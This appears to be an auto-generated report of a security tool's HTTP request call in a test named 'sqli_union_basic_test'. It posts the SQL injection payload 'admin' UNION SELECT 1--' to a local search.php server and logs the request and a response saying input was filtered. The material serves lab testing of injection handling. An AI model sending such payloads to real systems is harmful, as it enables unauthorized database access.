# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: sqli_union_basic_test
- **Call ID**: 3JWqxtcfKCYB7QB3QmuWJ0fLVOT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'username=admin'' UNION SELECT 1-- '
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (283 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 34
Content-Type: application/x-www-form-urlencoded

username=admin%27+UNION+SELECT+1--
[info] remote 127.0.0.1:8080 is open
[info] dns: 195ns, connect: 160.527µs, server: 3.706191ms, total: 4.208813ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:283] saved to /home/djx/yakit-projects/temp/http-request-3188565595.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-4063056888.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:10:22 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
